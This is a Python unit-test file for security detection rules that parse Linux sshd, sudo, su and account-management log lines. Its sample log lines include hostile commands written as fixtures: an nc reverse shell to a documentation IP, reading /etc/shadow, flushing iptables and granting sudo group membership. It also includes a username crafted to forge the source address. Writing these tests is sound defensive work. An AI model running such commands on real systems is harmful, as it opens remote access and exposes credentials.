"""Linux rules against real sshd/sudo/su/shadow-utils log lines."""
import unittest

from detect_support import DetectionTestCase, syslog

SUDO = "bob : TTY=pts/0 ; PWD=/home/bob ; USER=root ; COMMAND="


class SshLines(DetectionTestCase):
    def test_source_address_cannot_be_forged_through_the_user_name(self):
        event = syslog("sshd", "Failed password for invalid user root from 198.51.100.7 port 22 ssh2 "
                               "from 203.0.113.9 port 51226 ssh2")
        self.assertEqual(event["source_ip"], "203.0.113.9")

    def test_user_name_with_spaces_and_ipv6_source(self):
        event = syslog("sshd", "Failed password for invalid user a b from 203.0.113.9 port 22 ssh2")
        self.assertEqual((event["user"], event["source_ip"]), ("a b", "203.0.113.9"))
        event = syslog("sshd", "Failed password for root from 2001:db8::9 port 22 ssh2")
        self.assertEqual((event["user"], event["source_ip"]), ("root", "2001:db8::9"))

    def test_accepted_logon_keeps_its_fields(self):
        event = syslog("sshd", "Accepted publickey for bob from 10.0.0.5 port 22 ssh2: RSA SHA256:x")
        self.assertEqual((event["user"], event["source_ip"]), ("bob", "10.0.0.5"))

    def test_newer_openssh_and_keyboard_interactive(self):
        for tag, text in (("sshd-session", "Failed password for root from 203.0.113.9 port 22 ssh2"),
                          ("sshd", "Failed keyboard-interactive/pam for root from 203.0.113.9 port 22 ssh2")):
            with self.subTest(tag=tag, text=text):
                self.setUp()
                self.assertSilent("SSH Brute Force", *[syslog(tag, text)] * 4)
                self.assertFires("SSH Brute Force", syslog(tag, text))

    def test_repeated_line_counts_every_attempt(self):
        self.assertFires("SSH Brute Force", syslog(
            "sshd", "message repeated 5 times: [ Failed password for root from 203.0.113.9 port 22 ssh2]"))

    def test_one_attempt_for_an_unknown_user_is_not_counted_twice(self):
        attempt = [syslog("sshd", "Invalid user eve from 203.0.113.9 port 22"),
                   syslog("sshd", "Failed password for invalid user eve from 203.0.113.9 port 22 ssh2")]
        self.assertSilent("SSH Brute Force", *attempt * 4)
        self.assertFires("SSH Brute Force", *attempt)


class Escalation(DetectionTestCase):
    def test_every_way_to_a_root_shell(self):
        for command in ("/bin/su -", "/usr/bin/su", "/bin/su - root", "/bin/bash", "/usr/bin/bash -i",
                        "/usr/bin/zsh", "/bin/sh"):
            with self.subTest(command=command):
                self.assertFires("sudo to shell", syslog("sudo", SUDO + command))

    def test_single_commands_and_other_users_are_not_a_root_shell(self):
        for line in (SUDO + "/usr/bin/apt update", SUDO + "/bin/bash /opt/backup.sh", SUDO + "/bin/su postgres",
                     SUDO.replace("root", "postgres") + "/bin/bash"):
            with self.subTest(line=line):
                self.assertSilent("sudo to shell", syslog("sudo", line))

    def test_failed_su_is_not_reported_as_a_switch_to_root(self):
        alert = self.feed(syslog("su", "FAILED SU (to root) bob on pts/0"))[0]
        self.assertIn("failed", alert["description"])
        self.assertIn("switched", self.feed(syslog("su", "(to root) bob on pts/0"))[0]["description"])


class SudoCommands(DetectionTestCase):
    def test_risky_commands(self):
        for command in ("/usr/bin/curl http://x", "/bin/nc -e /bin/sh 203.0.113.9 4444", "/usr/bin/chmod  777 /etc",
                        "/usr/sbin/usermod -aG sudo eve", "/bin/cat /etc/shadow", "/sbin/iptables -F"):
            with self.subTest(command=command):
                self.assertFires("Suspicious Sudo Command", syslog("sudo", SUDO + command))

    def test_only_the_command_counts_and_only_whole_words(self):
        for line in (SUDO + "/usr/bin/rsync -e ssh a b", SUDO + "/usr/bin/apt install libcurl4",
                     SUDO.replace("/home/bob", "/opt/curl") + "/bin/ls"):
            with self.subTest(line=line):
                self.assertSilent("Suspicious Sudo Command", syslog("sudo", line))


class Accounts(DetectionTestCase):
    def test_creation_is_one_alert_with_the_right_name(self):
        alert = self.feed(syslog("useradd", "new user: name=eve, UID=1002, GID=1002, home=/home/eve"))[0]
        self.assertEqual(alert["related_user"], "eve")
        for text in ("new group: name=eve, GID=1002", "failed adding user 'eve', exit code: 9"):
            self.assertSilent("New Linux User", syslog("useradd", text))

    def test_every_tool_that_grants_the_group(self):
        for tag, text in (("usermod", "add 'eve' to group 'sudo'"), ("useradd", "add 'eve' to group 'wheel'"),
                          ("gpasswd", "user eve added by root to group sudo"),
                          ("usermod", "add 'eve' to group 'admin'")):
            with self.subTest(tag=tag, text=text):
                alerts = [a for a in self.feed(syslog(tag, text)) if "Privileged Group" in a["rule_name"]]
                self.assertEqual([a["related_user"] for a in alerts], ["eve"])

    def test_privileged_words_elsewhere_are_not_a_grant(self):
        for tag, text in (("usermod", "add 'admin' to group 'docker'"),
                          ("groupadd", "group added to /etc/group: name=badminton, GID=1005"),
                          ("gpasswd", "user eve removed by root from group sudo")):
            with self.subTest(tag=tag, text=text):
                self.assertSilent("Privileged Group", syslog(tag, text))


if __name__ == "__main__":
    unittest.main()
